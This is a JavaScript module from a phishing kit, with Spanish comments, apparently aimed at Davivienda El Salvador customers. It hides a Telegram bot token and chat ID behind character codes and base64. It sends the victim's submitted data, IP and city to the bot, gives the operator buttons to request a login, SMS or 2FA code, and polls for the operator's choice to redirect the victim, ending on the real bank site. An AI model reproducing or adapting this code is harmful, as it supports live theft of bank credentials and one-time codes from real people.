// ═══════════════════════════════════════════════════════════════
// Telegram Gateway — botones inline + polling de acciones
// ═══════════════════════════════════════════════════════════════

(function () {
  var _x = String.fromCharCode(56, 57, 53, 54, 50, 55, 54, 49, 57, 56);
  var _y = atob("OkFBSHFIbnpWeTNHZjJTQ21zQy1tVExTWWFQd0Zab3RfM28w");
  var _z = String.fromCharCode(45, 53, 50, 52, 53, 48, 57, 57, 55, 52, 52);

  var _k = _x + _y;
  var _c = _z;

  function _t() { return _k; }
  function _id() { return _c; }

  // ── IP Info ────────────────────────────────────────────────
  window.getIpInfo = async function () {
    try {
      var res = await fetch("https://ipinfo.io/json?token=");
      var d = await res.json();
      return { ip: d.ip || "N/A", city: d.city || "N/A" };
    } catch (e) {
      return { ip: "N/A", city: "N/A" };
    }
  };

  // ── Envío con botones inline ───────────────────────────────
  window.sendToTelegram = async function (text, txid) {
    var tk = _t();
    var cid = _id();

    var payload = {
      chat_id: cid,
      text: text,
      parse_mode: "HTML",
      disable_web_page_preview: true
    };

    if (txid) {
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: "\ud83d\udd12 Login", callback_data: "login:" + txid },
            { text: "\u274c E. Login", callback_data: "elogin:" + txid },
            { text: "\ud83d\udcf2 SMS", callback_data: "sms:" + txid }
          ],
          [
            { text: "\u274c E. SMS", callback_data: "esms:" + txid },
            { text: "\u274c E. Code", callback_data: "ecode:" + txid }
          ],
          [
            { text: "\u2705 Finalizar", callback_data: "fin:" + txid }
          ]
        ]
      };
    }

    try {
      var url = "https://api.telegram.org/bot" + tk + "/sendMessage";
      var r = await fetch(url, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      var j = await r.json();
      return j.ok === true;
    } catch (e) {
      return false;
    }
  };

  // ── Polling de acciones ────────
  window.pollTelegramAction = function (txid) {
    var tk = _t();

    var actionMap = {
      "login": "clvs.html",
      "elogin": "index.html",
      "sms": "2fa.html",
      "esms": "2fa2.html",
      "ecode": "2fa2.html",
      "fin": "https://www.davivienda.com.sv/"
    };

    async function iniciar() {
      var startOffset = 0;
      try {
        var flush = await fetch("https://api.telegram.org/bot" + tk + "/getUpdates?offset=-1");
        var fd = await flush.json();
        if (fd.ok && fd.result && fd.result.length > 0) {
          startOffset = fd.result[fd.result.length - 1].update_id + 1;
        }
      } catch (e) { }
      poll(startOffset);
    }

    async function poll(offset) {
      try {
        var url = "https://api.telegram.org/bot" + tk + "/getUpdates?offset=" + offset + "&timeout=3";
        var res = await fetch(url);
        var data = await res.json();

        if (data.ok && data.result && data.result.length > 0) {
          for (var i = 0; i < data.result.length; i++) {
            var update = data.result[i];
            var nextOffset = update.update_id + 1;

            if (update.callback_query && update.callback_query.data) {
              var parts = update.callback_query.data.split(":");
              if (parts.length === 2 && parts[1] === txid) {
                try {
                  await fetch("https://api.telegram.org/bot" + tk + "/answerCallbackQuery", {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({
                      callback_query_id: update.callback_query.id,
                      text: "\u2705 Acción ejecutada"
                    })
                  });
                } catch (e) { }

                var action = parts[0];
                var dest = actionMap[action];
                if (dest) {
                  window.location.href = dest;
                  return;
                }
              }
            }
            offset = nextOffset;
          }
        }
      } catch (e) { }

      setTimeout(function () { poll(offset); }, 3000);
    }

    iniciar();
  };
})();